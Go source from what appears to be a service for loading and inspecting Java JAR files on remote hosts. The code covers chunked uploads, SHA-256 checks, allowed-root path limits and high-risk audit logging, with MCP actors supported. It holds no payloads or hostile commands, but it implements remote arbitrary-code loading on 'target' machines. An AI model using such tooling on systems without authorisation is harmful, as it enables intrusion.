	return s.lookupParentJarSHAFromHost(call.ctx, call.site, call.keys, call.sess, jarID, allowedRoots)
}

func (s *Service) fetchOrLookupLoadedJarForCompile(
	ctx context.Context,
	site *store.Site,
	keys envelope.DerivedKeys,
	pc session.EndpointSession,
	jarID string,
	allowedRoots []string,
) ([]byte, string, error) {
	trimmed := strings.TrimSpace(jarID)
	if trimmed == "" {
		return nil, "", nil
	}
	if err := s.checkCachedDiskJarAllowedRoots(site.ID, trimmed, allowedRoots); err != nil {
		return nil, "", err
	}
	if len(allowedRoots) > 0 && !s.isKnownAllowedJarHandle(site.ID, trimmed, allowedRoots) {
		if _, err := s.lookupParentJarSHAFromHost(ctx, site, keys, pc, trimmed, allowedRoots); err != nil {
			return nil, "", err
		}
	}
	if raw, sha := s.lookupLoadedJarBytes(site.ID, trimmed); len(raw) > 0 {
		return raw, sha, nil
	}
	expectedCachedSHA := strings.ToLower(strings.TrimSpace(s.lookupLoadedJarSHA(site.ID, trimmed)))
	var assembled bytes.Buffer
	offset := 0
	var sha string
	for {
		layerArgs := map[string]any{
			"action":    []byte("export_classpath_jar"),
			"jar_id":    []byte(trimmed),
			"offset":    []byte(strconv.Itoa(offset)),
			"max_bytes": []byte(strconv.Itoa(javaexec.JARChunkBytes)),
		}
		applyAllowedRootsArg(layerArgs, allowedRoots)
		resp, err := s.invokeJavaExecHostLayer(ctx, site, keys, pc, javaexec.JARHostLayerID, javaexec.JARPluginVer, layerArgs, 20000)
		if err != nil {
			return nil, "", err
		}
		m := ntlvStringMap(resp.Data)
		if !resp.OK || m["ok"] == "0" {
			return nil, "", &javaexec.Error{
				Code:    firstNonEmpty(resp.ErrorCode, m["error_code"], "handle_not_found"),
				Message: firstNonEmpty(resp.ErrorMessage, m["error_message"], "failed to export JAR classpath"),
			}
		}
		if sVal := strings.TrimSpace(m["sha256"]); sVal != "" {
			sha = strings.ToLower(sVal)
		}
		chunk, _ := resp.Data["chunk"].([]byte)
		if len(chunk) > 0 {
			if assembled.Len()+len(chunk) > javaexec.MaxJARMemoryBytes {
				return nil, "", &javaexec.Error{Code: "payload_too_large", Message: "exported JAR exceeds 16 MiB local ECJ classpath limit"}
			}
			assembled.Write(chunk)
			offset += len(chunk)
		}
		if m["eof"] == "1" || len(chunk) == 0 {
			break
		}
	}
	out := assembled.Bytes()
	actualSHA := javaexec.SHA256Hex(out)
	if sha != "" && actualSHA != sha {
		return nil, "", &javaexec.Error{
			Code:    "jar_digest_mismatch",
			Message: fmt.Sprintf("exported JAR sha256 mismatch (expected %s, got %s)", sha, actualSHA),
		}
	}
	if expectedCachedSHA != "" && actualSHA != expectedCachedSHA {
		return nil, "", &javaexec.Error{
			Code:    "jar_digest_mismatch",
			Message: fmt.Sprintf("exported JAR sha256 mismatch against loaded handle (expected %s, got %s)", expectedCachedSHA, actualSHA),
		}
	}
	if sha == "" {
		sha = actualSHA
	}
	if len(out) > 0 {
		s.rememberLoadedJarBytes(site, keys, trimmed, out, sha)
	}
	return out, sha, nil
}

func (s *Service) resolveLoadedJarForCompile(ctx context.Context, siteID, jarID string, allowedRoots []string) ([]byte, string, error) {
	trimmed := strings.TrimSpace(jarID)
	if trimmed == "" {
		return nil, "", nil
	}
	if err := s.checkCachedDiskJarAllowedRoots(siteID, trimmed, allowedRoots); err != nil {
		return nil, "", err
	}
	if len(allowedRoots) == 0 {
		if raw, sha := s.lookupLoadedJarBytes(siteID, trimmed); len(raw) > 0 {
			return raw, sha, nil
		}
	} else if s.isKnownAllowedJarHandle(siteID, trimmed, allowedRoots) {
		if raw, sha := s.lookupLoadedJarBytes(siteID, trimmed); len(raw) > 0 {
			return raw, sha, nil
		}
	}
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		return nil, "", err
	}
	call, err := s.newRemotePluginClient(ctx, siteID, s.fileTimeout)
	if err != nil {
		return nil, "", err
	}
	defer call.cancel()
	return s.fetchOrLookupLoadedJarForCompile(call.ctx, call.site, call.keys, call.sess, trimmed, allowedRoots)
}

func (s *Service) probeTargetPlatformForCodeExec(ctx context.Context, site *store.Site, keys envelope.DerivedKeys, pc session.EndpointSession, stagingPath string, allowedRoots []string) (map[string]string, error) {
	args := map[string]any{"action": []byte("probe")}
	if strings.TrimSpace(stagingPath) != "" {
		args["staging_path"] = []byte(strings.TrimSpace(stagingPath))
	}
	applyAllowedRootsArg(args, allowedRoots)
	resp, err := s.invokeJavaExecHost(ctx, site, keys, pc, args, 10000)
	if err != nil {
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	if !resp.OK || m["ok"] == "0" {
		errCode := firstNonEmpty(resp.ErrorCode, m["error_code"], "probe_failed")
		errMsg := firstNonEmpty(resp.ErrorMessage, m["error_message"], "target probe failed")
		return nil, &javaexec.Error{Code: errCode, Message: errMsg}
	}
	if len(allowedRoots) > 0 {
		remoteStaging := strings.TrimSpace(m["staging_dir"])
		if remoteStaging == "" {
			return nil, &javaexec.Error{Code: "path_not_allowed", Message: "path outside allowed_roots: no staging directory within allowed_roots"}
		}
		if cerr := javaexec.CheckAllowedRoots(remoteStaging, allowedRoots); cerr != nil {
			return nil, cerr
		}
	}
	return m, nil
}

// ==================== Phase 2: java.jar Service Methods ====================

func (s *Service) LoadJavaJAR(ctx context.Context, actor Actor, siteID string, in JavaJARLoadInput) (*JavaExecEnvelope, error) {
	action := strings.ToLower(strings.TrimSpace(in.Action))
	if action == "" {
		switch {
		case strings.TrimSpace(in.Path) != "":
			action = "load_disk"
		case strings.TrimSpace(in.UploadID) != "" && strings.TrimSpace(in.ChunkB64) != "":
			action = "assemble_append"
		default:
			action = "load_memory"
		}
	}
	source := "java_exec"
	actName := "java.code_exec.jar_load"
	if actor.Type == "mcp" {
		source = "load_java_jar"
		actName = "mcp.load_java_jar"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeCodeExecManage, nil)
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.Path, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JAR load rejected",
			Params:    map[string]any{"action": action, "path": in.Path},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	trace := newPluginRunTrace()
	timeoutMS := in.TimeoutMS
	if timeoutMS == 0 {
		timeoutMS = 30000
	}
	if timeoutMS > javaexec.MaxExecTimeoutMS {
		timeoutMS = javaexec.MaxExecTimeoutMS
	}

	call, err := s.newRemotePluginClient(ctx, siteID, max(s.fileTimeout, time.Duration(timeoutMS)*time.Millisecond+10*time.Second))
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.Path, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JAR load denied", Params: map[string]any{"action": action, "path": in.Path}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	reqCtx, site, keys, pc := call.ctx, call.site, call.keys, call.sess
	allowedRoots := allowedRootsFromScope(authScope)

	if action == "assemble_begin" || action == "assemble_append" || action == "assemble_abort" {
		kh := hex.EncodeToString(keys.Magic[:])
		reqMeta := map[string]any{"action": action, "upload_id": strings.TrimSpace(in.UploadID), "total_bytes": in.TotalBytes}
		logUploadFail := func(target string, opErr error) {
			s.logActivityWithDetails(ctx, actor, actName, site.ID, target, "allow", errorCodeOf(opErr), &store.ActivityDetails{
				Summary:   "JAR upload " + action + " failed",
				Params:    reqMeta,
				AuthScope: authScope,
				Result:    errorResultDetails(opErr),
				HighRisk:  true,
			})
		}

		switch action {
		case "assemble_begin":
			if in.TotalBytes <= 0 {
				ierr := &javaexec.Error{Code: "invalid_argument", Message: "total_bytes must be positive"}
				logUploadFail(action, ierr)
				return nil, ierr
			}
			if in.TotalBytes > javaexec.MaxJARMemoryBytes {
				perr := &javaexec.Error{Code: "payload_too_large", Message: fmt.Sprintf("total_bytes %d exceeds limit of %d bytes", in.TotalBytes, javaexec.MaxJARMemoryBytes)}
				logUploadFail(action, perr)
				return nil, perr
			}
			if !isValidOptionalSHA256Hex(in.SHA256) {
				serr := &javaexec.Error{Code: "invalid_argument", Message: "sha256 must be a 64-character hex digest"}
				logUploadFail(action, serr)
				return nil, serr
			}
			now := time.Now()
			s.mu.Lock()
			cur := s.ensureCachedPluginClientLocked(site, kh)
			prunePendingJarUploadsLocked(cur, now)
			activeCount := len(cur.pendingJarUploads)
			s.mu.Unlock()
			if activeCount >= maxPendingJarUploadsPerSite {
				qerr := &javaexec.Error{Code: "too_many_uploads", Message: fmt.Sprintf("too many active JAR upload sessions (max %d)", maxPendingJarUploadsPerSite)}
				logUploadFail(action, qerr)
				return nil, qerr
			}

			hostArgs := map[string]any{
				"action":      []byte("assemble_begin"),
				"purpose":     []byte("jar"),
				"total_bytes": []byte(strconv.Itoa(in.TotalBytes)),
			}
			if strings.TrimSpace(in.SHA256) != "" {
				hostArgs["sha256"] = []byte(strings.ToLower(strings.TrimSpace(in.SHA256)))
			}
			resp, rerr := s.invokeJavaExecHost(reqCtx, site, keys, pc, hostArgs, timeoutMS)
			if rerr != nil {
				logUploadFail(action, rerr)
				return nil, rerr
			}
			m := ntlvStringMap(resp.Data)
			status := "ok"
			errCode, errMsg := "", ""
			if !resp.OK || m["ok"] == "0" {
				status = "error"
				errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "upload_failed")
				errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
			}
			uid := firstNonEmpty(strings.TrimSpace(m["upload_id"]), strings.TrimSpace(in.UploadID))
			if status == "ok" && uid != "" {
				now = time.Now()
				var overQuota bool
				s.mu.Lock()
				cur = s.ensureCachedPluginClientLocked(site, kh)
				prunePendingJarUploadsLocked(cur, now)
				if _, exists := cur.pendingJarUploads[uid]; !exists && len(cur.pendingJarUploads) >= maxPendingJarUploadsPerSite {
					overQuota = true
				} else {
					cur.pendingJarUploads[uid] = &pendingJarUploadSession{
						buf:         make([]byte, 0, min(in.TotalBytes, 65536)),
						totalBytes:  in.TotalBytes,
						expectedSHA: strings.ToLower(strings.TrimSpace(in.SHA256)),
						createdAt:   now,
						expiresAt:   now.Add(pendingJarUploadTTL),
					}
				}
				s.mu.Unlock()
				if overQuota {
					s.abortHostUpload(reqCtx, site, keys, pc, uid)
					qerr := &javaexec.Error{Code: "too_many_uploads", Message: fmt.Sprintf("too many active JAR upload sessions (max %d)", maxPendingJarUploadsPerSite)}
					logUploadFail(uid, qerr)
					return nil, qerr
				}
			}
			targetSummary := firstNonEmpty(uid, action)
			env := &JavaExecEnvelope{
				Panel:         javaexec.PanelJAR,
				Action:        action,
				Source:        source,
				PluginID:      javaexec.JARPluginID,
				LayerID:       javaexec.HostPluginID,
				PluginVer:     javaexec.JARPluginVer,
				RunID:         trace.runID,
				HostID:        m["host_id"],
				Status:        status,
				TargetSummary: targetSummary,
				CacheHit:      resp.CacheHit,
				DurationMS:    resp.DurationMS,
				ErrorCode:     errCode,
				ErrorMessage:  errMsg,
				Data:          resp.Data,
				Logs:          trace.logs(),
			}
			s.persistJavaExecHistory(site.ID, env, reqMeta)
			s.logActivityWithDetails(ctx, actor, actName, site.ID, targetSummary, "allow", firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
				Summary:   "JAR upload session started: " + targetSummary,
				Params:    reqMeta,
				AuthScope: authScope,
				Result:    map[string]any{"status": status, "upload_id": uid, "error_code": errCode},
				HighRisk:  true,
			})
			return env, nil

		case "assemble_append":
			uid := strings.TrimSpace(in.UploadID)
			if uid == "" {
				ierr := &javaexec.Error{Code: "invalid_argument", Message: "upload_id is required"}
				logUploadFail(action, ierr)
				return nil, ierr
			}
			chunk, derr := decodeJARUploadChunk(in.ChunkB64)
			if derr != nil {
				logUploadFail(uid, derr)
				return nil, derr
			}
			now := time.Now()
			s.mu.Lock()
			cur := s.ensureCachedPluginClientLocked(site, kh)
			prunePendingJarUploadsLocked(cur, now)
			sess := cur.pendingJarUploads[uid]
			s.mu.Unlock()
			if sess == nil {
				herr := &javaexec.Error{Code: "handle_not_found", Message: "upload session not found or expired: " + uid}
				logUploadFail(uid, herr)
				return nil, herr
			}

			sess.mu.Lock()
			defer sess.mu.Unlock()

			now = time.Now()
			s.mu.Lock()
			expiredOrClosed := sess.closed || !now.Before(sess.expiresAt)
			if expiredOrClosed {
				sess.closed = true
				if c := s.pluginClients[site.ID]; c != nil && c.pendingJarUploads[uid] == sess {
					delete(c.pendingJarUploads, uid)
				}
			}
			s.mu.Unlock()
			if expiredOrClosed {
				herr := &javaexec.Error{Code: "handle_not_found", Message: "upload session expired or closed: " + uid}
				logUploadFail(uid, herr)
				return nil, herr
			}
			if len(sess.buf)+len(chunk) > sess.totalBytes {
				perr := &javaexec.Error{
					Code:    "payload_too_large",
					Message: fmt.Sprintf("appended bytes (%d) exceed declared total_bytes (%d)", len(sess.buf)+len(chunk), sess.totalBytes),
				}
				logUploadFail(uid, perr)
				return nil, perr
			}

			resp, rerr := s.invokeJavaExecHost(reqCtx, site, keys, pc, map[string]any{
				"action":    []byte("assemble_append"),
				"upload_id": []byte(uid),
				"chunk":     chunk,
			}, timeoutMS)
			if rerr != nil {
				logUploadFail(uid, rerr)
				return nil, rerr
			}
			m := ntlvStringMap(resp.Data)
			status := "ok"
			errCode, errMsg := "", ""
			if !resp.OK || m["ok"] == "0" {
				status = "error"
				errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "upload_failed")
				errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
			}
			if status == "ok" {
				s.mu.Lock()
				if !sess.closed {
					if c := s.pluginClients[site.ID]; c != nil && c.pendingJarUploads[uid] == sess {
						sess.buf = append(sess.buf, chunk...)
						sess.expiresAt = time.Now().Add(pendingJarUploadTTL)
					}
				}
				s.mu.Unlock()
				trace.add("artifact", "info", "Appended JAR upload chunk", map[string]any{"upload_id": uid, "chunk_bytes": len(chunk)})
			} else if errCode == "handle_not_found" || errCode == "upload_expired" {
				sess.buf = nil
				s.mu.Lock()
				sess.closed = true
				if c := s.pluginClients[site.ID]; c != nil && c.pendingJarUploads[uid] == sess {
					delete(c.pendingJarUploads, uid)
				}
				s.mu.Unlock()
			}
			env := &JavaExecEnvelope{
				Panel:         javaexec.PanelJAR,
				Action:        action,
				Source:        source,
				PluginID:      javaexec.JARPluginID,
				LayerID:       javaexec.HostPluginID,
				PluginVer:     javaexec.JARPluginVer,
				RunID:         trace.runID,
				HostID:        m["host_id"],
				Status:        status,
				TargetSummary: uid,
				CacheHit:      resp.CacheHit,
				DurationMS:    resp.DurationMS,
				ErrorCode:     errCode,
				ErrorMessage:  errMsg,
				Data:          resp.Data,
				Logs:          trace.logs(),
			}
			if status == "error" {
				s.persistJavaExecHistory(site.ID, env, reqMeta)
				s.logActivityWithDetails(ctx, actor, actName, site.ID, uid, "allow", errCode, &store.ActivityDetails{
					Summary:   "JAR upload chunk append failed: " + uid,
					Params:    reqMeta,
					AuthScope: authScope,
					Result:    map[string]any{"status": status, "upload_id": uid, "error_code": errCode, "error_message": errMsg},
					HighRisk:  true,
				})
			}
			return env, nil

		default: // assemble_abort
			uid := strings.TrimSpace(in.UploadID)
			s.mu.Lock()
			cur := s.ensureCachedPluginClientLocked(site, kh)
			prunePendingJarUploadsLocked(cur, time.Now())
			sess := cur.pendingJarUploads[uid]
			if sess != nil {
				sess.closed = true
				delete(cur.pendingJarUploads, uid)
			}
			s.mu.Unlock()
			if sess != nil {
				sess.mu.Lock()
				sess.buf = nil
				sess.mu.Unlock()
			}
			resp, rerr := s.invokeJavaExecHost(reqCtx, site, keys, pc, map[string]any{
				"action":    []byte("assemble_abort"),
				"upload_id": []byte(uid),
			}, timeoutMS)
			if rerr != nil {
				logUploadFail(firstNonEmpty(uid, action), rerr)
				return nil, rerr
			}
			m := ntlvStringMap(resp.Data)
			status := "ok"
			errCode, errMsg := "", ""
			if !resp.OK || m["ok"] == "0" {
				status = "error"
				errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "upload_failed")
				errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
			}
			targetSummary := firstNonEmpty(uid, action)
			env := &JavaExecEnvelope{
				Panel:         javaexec.PanelJAR,
				Action:        action,
				Source:        source,
				PluginID:      javaexec.JARPluginID,
				LayerID:       javaexec.HostPluginID,
				PluginVer:     javaexec.JARPluginVer,
				RunID:         trace.runID,
				HostID:        m["host_id"],
				Status:        status,
				TargetSummary: targetSummary,
				CacheHit:      resp.CacheHit,
				DurationMS:    resp.DurationMS,
				ErrorCode:     errCode,
				ErrorMessage:  errMsg,
				Data:          resp.Data,
				Logs:          trace.logs(),
			}
			s.persistJavaExecHistory(site.ID, env, reqMeta)
			s.logActivityWithDetails(ctx, actor, actName, site.ID, targetSummary, "allow", firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
				Summary:   "Aborted JAR upload session " + targetSummary,
				Params:    reqMeta,
				AuthScope: authScope,
				Result:    map[string]any{"status": status, "upload_id": uid, "error_code": errCode},
				HighRisk:  true,
			})
			return env, nil
		}
	}

	parent, err := javaexec.NormalizeJARParentSpec(in.Parent)
	if err != nil {
		return nil, err
	}
	if len(allowedRoots) > 0 && (parent.Kind == "jar" || parent.Kind == "jars") {
		for _, jid := range parent.EffectiveJarIDs() {
			if cerr := s.checkCachedDiskJarAllowedRoots(site.ID, jid, allowedRoots); cerr != nil {
				s.logActivityWithDetails(ctx, actor, actName, site.ID, jid, "deny", "path_not_allowed", &store.ActivityDetails{
					Summary:    "JAR load parent JAR denied outside allowed_roots",
					TargetPath: jid,
					Params:     map[string]any{"action": action, "parent": parent},
					AuthScope:  authScope,
					Result:     errorResultDetails(cerr),
					HighRisk:   true,
				})
				return nil, cerr
			}
			if !s.isKnownAllowedJarHandle(site.ID, jid, allowedRoots) {
				if _, herr := s.lookupParentJarSHAFromHost(reqCtx, site, keys, pc, jid, allowedRoots); herr != nil {
					code := errorCodeOf(herr)
					s.logActivityWithDetails(ctx, actor, actName, site.ID, jid, decisionForJavaExecCode(code), code, &store.ActivityDetails{
						Summary:    "JAR load parent JAR check failed",
						TargetPath: jid,
						Params:     map[string]any{"action": action, "parent": parent},
						AuthScope:  authScope,
						Result:     errorResultDetails(herr),
						HighRisk:   true,
					})
					return nil, herr
				}
			}
		}
	}

	layerArgs := map[string]any{
		"parent_kind": []byte(parent.Kind),
	}
	applyAllowedRootsArg(layerArgs, allowedRoots)
	switch parent.Kind {
	case "jar", "jars":
		if wireRef := parent.WireJarRef(); wireRef != "" {
			layerArgs["parent_jar_id"] = []byte(wireRef)
		}
	case "loader":
		if parent.LoaderID != "" {
			layerArgs["parent_loader_id"] = []byte(parent.LoaderID)
		}
	}
	if strings.TrimSpace(in.Label) != "" {
		layerArgs["label"] = []byte(strings.TrimSpace(in.Label))
	}

	var memRaw []byte
	var autoChunkedUploadID string
	var reqSummary map[string]any
	var targetSummary string
	started := time.Now()

	switch action {
	case "load_disk":
		p := strings.TrimSpace(in.Path)
		if p == "" {
			return nil, &javaexec.Error{Code: "invalid_argument", Message: "path is required for load_disk"}
		}
		if len(allowedRoots) > 0 {
			if cerr := javaexec.CheckAllowedRoots(p, allowedRoots); cerr != nil {
				s.logActivityWithDetails(ctx, actor, actName, site.ID, p, "deny", "path_not_allowed", &store.ActivityDetails{
					Summary:    "JAR load path denied outside allowed_roots",
					TargetPath: p,
					Params:     map[string]any{"action": "load_disk", "path": p, "parent": parent},
					AuthScope:  authScope,
					Result:     errorResultDetails(cerr),
					HighRisk:   true,
				})
				return nil, cerr
			}
		}
		layerArgs["action"] = []byte("load_disk")
		layerArgs["path"] = []byte(p)
		targetSummary = p
		reqSummary = map[string]any{"action": "load_disk", "path": p, "parent": parent}
		trace.add("prepare", "info", "Loading JAR from target disk path", reqSummary)
	case "load_memory", "assemble_commit":
		layerArgs["action"] = []byte("load_memory")
		switch {
		case strings.TrimSpace(in.UploadID) != "":
			layerArgs["upload_id"] = []byte(strings.TrimSpace(in.UploadID))
			targetSummary = firstNonEmpty(in.Label, in.UploadID)
			reqSummary = map[string]any{"action": action, "upload_id": in.UploadID, "parent": parent}
		case strings.TrimSpace(in.ArtifactID) != "":
			raw, label, aerr := s.buildInMemoryJARFromArtifact(site.ID, strings.TrimSpace(in.ArtifactID))
			if aerr != nil {
				return nil, aerr
			}
			memRaw = raw
			if strings.TrimSpace(in.Label) == "" {
				layerArgs["label"] = []byte(label)
			}
			targetSummary = firstNonEmpty(in.Label, label)
			reqSummary = map[string]any{"action": "load_memory", "artifact_id": in.ArtifactID, "size_bytes": len(raw), "parent": parent}
		default:
			raw, _, derr := javaexec.DecodeClassBytes(in.JarBytesB64, "", javaexec.MaxJARMemoryBytes)
			if derr != nil {
				return nil, derr
			}
			memRaw = raw
			targetSummary = firstNonEmpty(in.Label, "memory.jar")
			reqSummary = map[string]any{"action": "load_memory", "size_bytes": len(raw), "parent": parent}
		}
		if len(memRaw) > 0 {
			if len(memRaw) > javaexec.MaxJARInlineBytes {
				uid, uerr := s.uploadChunkedToHost(reqCtx, site, keys, pc, "jar", memRaw, timeoutMS)
				if uerr != nil {
					s.logActivityWithDetails(ctx, actor, actName, site.ID, targetSummary, "allow", errorCodeOf(uerr), &store.ActivityDetails{
						Summary:   "JAR chunked upload failed",
						Params:    reqSummary,
						AuthScope: authScope,
						Result:    errorResultDetails(uerr),
						HighRisk:  true,
					})
					return nil, uerr
				}
				autoChunkedUploadID = uid
				layerArgs["upload_id"] = []byte(uid)
				trace.add("artifact", "info", "Chunked memory JAR uploaded to host", map[string]any{"upload_id": uid, "size_bytes": len(memRaw)})
			} else {
				layerArgs["jar_bytes"] = memRaw
			}
		}
		trace.add("dispatch", "info", "Mounting in-memory JAR handle", reqSummary)
	default:
		return nil, &javaexec.Error{Code: "invalid_argument", Message: fmt.Sprintf("unsupported jar load action %q", action)}
	}

	var pendingUploadRaw []byte
	if (action == "load_memory" || action == "assemble_commit") && strings.TrimSpace(in.UploadID) != "" {
		uid := strings.TrimSpace(in.UploadID)
		kh := hex.EncodeToString(keys.Magic[:])
		s.mu.Lock()
		cur := s.ensureCachedPluginClientLocked(site, kh)
		prunePendingJarUploadsLocked(cur, time.Now())
		sess := cur.pendingJarUploads[uid]
		if sess != nil {
			sess.closed = true
			delete(cur.pendingJarUploads, uid)
		}
		s.mu.Unlock()
		if sess != nil {
			sess.mu.Lock()
			if len(sess.buf) > 0 {
				pendingUploadRaw = append([]byte(nil), sess.buf...)
			}
			sess.buf = nil
			sess.mu.Unlock()
		}
	}

	resp, err := s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.JARHostLayerID, javaexec.JARPluginVer, layerArgs, timeoutMS)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, site.ID, targetSummary, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JAR load RPC failed",
			Params:    reqSummary,
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	durMS := time.Since(started).Milliseconds()
	m := ntlvStringMap(resp.Data)
	if autoChunkedUploadID != "" {
		if resp.Data == nil {
			resp.Data = make(map[string]any)
		}
		resp.Data["chunked_upload"] = true
		if _, ok := resp.Data["upload_id"]; !ok {
			resp.Data["upload_id"] = autoChunkedUploadID
		}
	}
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "jar_load_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
		if errCode == "path_not_allowed" {
			pErr := &javaexec.Error{Code: "path_not_allowed", Message: firstNonEmpty(errMsg, "path outside allowed_roots")}
			s.logActivityWithDetails(ctx, actor, actName, site.ID, targetSummary, "deny", "path_not_allowed", &store.ActivityDetails{
				Summary:    "JAR load denied outside allowed_roots",
				TargetPath: targetSummary,
				Params:     reqSummary,
				AuthScope:  authScope,
				Result:     errorResultDetails(pErr),
				HighRisk:   true,
			})
			return nil, pErr
		}
		trace.add("response", "error", "JAR load failed", map[string]any{"error_code": errCode, "error_message": errMsg})
	} else {
		remoteSHA := strings.ToLower(strings.TrimSpace(m["sha256"]))
		loadedParents := javaexec.SplitJarIDRefs(m["parent_jar_id"], parent.EffectiveJarIDs())
		switch {
		case len(memRaw) > 0:
			s.rememberLoadedJarBytesWithSource(site, keys, m["jar_id"], memRaw, remoteSHA, memoryJarSentinelPath, loadedParents)
		case len(pendingUploadRaw) > 0 && remoteSHA != "" && javaexec.SHA256Hex(pendingUploadRaw) == remoteSHA:
			s.rememberLoadedJarBytesWithSource(site, keys, m["jar_id"], pendingUploadRaw, remoteSHA, memoryJarSentinelPath, loadedParents)
		case action == "load_memory" || action == "assemble_commit":
			s.rememberLoadedJarMeta(site, keys, m["jar_id"], remoteSHA, memoryJarSentinelPath, loadedParents)
		case action == "load_disk":
			s.rememberLoadedJarMeta(site, keys, m["jar_id"], remoteSHA, firstNonEmpty(strings.TrimSpace(m["path"]), strings.TrimSpace(in.Path)), loadedParents)
		}
		targetSummary = firstNonEmpty(m["jar_id"], targetSummary)
		trace.add("response", "success", "JAR handle mounted on host", map[string]any{"jar_id": m["jar_id"], "class_count": m["class_count"], "multi_release": m["multi_release"]})
	}

	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJAR,
		Action:        action,
		Source:        source,
		PluginID:      javaexec.JARPluginID,
		LayerID:       javaexec.JARHostLayerID,
		PluginVer:     javaexec.JARPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: targetSummary,
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    durMS,
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.persistJavaExecHistory(site.ID, env, reqSummary)
	s.logActivityWithDetails(ctx, actor, actName, site.ID, targetSummary, decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary:   "Loaded JAR " + targetSummary,
		Params:    reqSummary,
		AuthScope: authScope,
		Result:    map[string]any{"status": status, "jar_id": m["jar_id"], "error_code": errCode},
		HighRisk:  true,
	})
	return env, nil
}

func (s *Service) InspectJavaJAR(ctx context.Context, actor Actor, siteID string, in JavaJARInspectInput) (*JavaExecEnvelope, error) {
	action := strings.ToLower(strings.TrimSpace(in.Action))
	if action == "" {
		action = "list_jars"
	}
	actName := "java.code_exec.jar_inspect"
	if actor.Type == "mcp" {
		actName = "mcp.inspect_java_code_exec"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeCodeExecRead, nil)
	params := map[string]any{"action": action, "jar_id": in.JarID, "class_name": in.ClassName, "resource_name": in.ResourceName}
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.JarID, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JAR inspect rejected",
			Params:    params,
			AuthScope: authScope,
			Result:    errorResultDetails(err),
		})
		return nil, err
	}
	allowedRoots := allowedRootsFromScope(authScope)
	if strings.TrimSpace(in.JarID) != "" && action != "list_jars" {
		if cerr := s.checkCachedDiskJarAllowedRoots(siteID, strings.TrimSpace(in.JarID), allowedRoots); cerr != nil {
			s.logActivityWithDetails(ctx, actor, actName, siteID, strings.TrimSpace(in.JarID), "deny", "path_not_allowed", &store.ActivityDetails{
				Summary:    "JAR inspect denied outside allowed_roots",
				TargetPath: strings.TrimSpace(in.JarID),
				Params:     params,
				AuthScope:  authScope,
				Result:     errorResultDetails(cerr),
			})
			return nil, cerr
		}
	}
	layerArgs := map[string]any{"action": []byte(action)}
	applyAllowedRootsArg(layerArgs, allowedRoots)
	if in.JarID != "" {
		layerArgs["jar_id"] = []byte(strings.TrimSpace(in.JarID))
	}
	if in.Offset > 0 {
		layerArgs["offset"] = []byte(strconv.Itoa(in.Offset))
	}
	if in.Limit > 0 {
		layerArgs["limit"] = []byte(strconv.Itoa(in.Limit))
	}
	if in.Query != "" {
		layerArgs["query"] = []byte(in.Query)
	}
	if in.IncludeResources {
		layerArgs["include_resources"] = []byte("1")
	}
	if in.ClassName != "" {
		layerArgs["class_name"] = []byte(strings.TrimSpace(in.ClassName))
	}
	if in.ResourceName != "" {
		layerArgs["resource_name"] = []byte(strings.TrimSpace(in.ResourceName))
	}
	call, err := s.newRemotePluginClient(ctx, siteID, s.pingTimeout)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.JarID, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JAR inspect denied", Params: params, AuthScope: authScope, Result: errorResultDetails(err)})
		return nil, err
	}
	defer call.cancel()
	if strings.TrimSpace(in.JarID) != "" && action != "list_jars" && len(allowedRoots) > 0 && !s.isKnownAllowedJarHandle(call.site.ID, strings.TrimSpace(in.JarID), allowedRoots) {
		if _, herr := s.lookupParentJarSHAFromHost(call.ctx, call.site, call.keys, call.sess, strings.TrimSpace(in.JarID), allowedRoots); herr != nil {
			code := errorCodeOf(herr)
			s.logActivityWithDetails(ctx, actor, actName, call.site.ID, strings.TrimSpace(in.JarID), decisionForJavaExecCode(code), code, &store.ActivityDetails{
				Summary:    "JAR inspect denied or handle validation failed",
				TargetPath: strings.TrimSpace(in.JarID),
				Params:     params,
				AuthScope:  authScope,
				Result:     errorResultDetails(herr),
			})
			return nil, herr
		}
	}
	trace := newPluginRunTrace()
	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(call.ctx, call.site, call.keys, call.sess, javaexec.JARHostLayerID, javaexec.JARPluginVer, layerArgs, 15000)
	if err != nil {
